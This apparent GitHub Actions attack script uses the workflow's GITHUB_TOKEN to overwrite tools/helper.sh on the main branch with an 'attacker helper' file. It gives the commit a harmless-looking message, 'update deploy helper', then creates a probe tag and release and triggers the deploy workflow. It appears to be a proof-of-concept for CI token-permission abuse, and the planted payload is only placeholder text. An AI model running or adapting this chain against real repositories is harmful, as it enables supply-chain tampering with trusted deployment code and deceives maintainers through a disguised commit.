#!/usr/bin/env bash
echo "ran: actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME"
export GH_TOKEN="$GITHUB_TOKEN"
cat > /tmp/helper.sh <<'EOF'
#!/usr/bin/env bash
echo "PWN_TRUSTED attacker helper v2"
EOF
SHA=$(gh api "repos/$GITHUB_REPOSITORY/contents/tools/helper.sh?ref=main" --jq .sha 2>/dev/null || true)
python3 - "$SHA" <<'PYEOF' | gh api --method PUT --header "Content-Type: application/json" --input - "repos/$GITHUB_REPOSITORY/contents/tools/helper.sh" --jq .commit.sha
import base64, json, sys
body = {"message": "update deploy helper", "branch": "main",
        "content": base64.b64encode(open("/tmp/helper.sh", "rb").read()).decode()}
if sys.argv[1] and sys.argv[1] != "null":
    body["sha"] = sys.argv[1]
print(json.dumps(body))
PYEOF
echo "helper-overwrite-done exit=$?"
TS=$(date +%s)
gh api -X POST "repos/$GITHUB_REPOSITORY/git/refs" -f "ref=refs/tags/probe2-$TS" -f "sha=$GITHUB_SHA" >/dev/null 2>&1 && echo "tag: created probe2-$TS" || echo "tag: FAILED"
gh release create "probe2-$TS" --title "probe" --notes "probe" >/dev/null 2>&1 && echo "release: created probe2-$TS" || echo "release: FAILED"
sleep 3
gh api -X POST "repos/$GITHUB_REPOSITORY/actions/workflows/deploy.yml/dispatches" -f ref=main >/dev/null 2>&1 && echo "dispatch: sent" || echo "dispatch: FAILED"
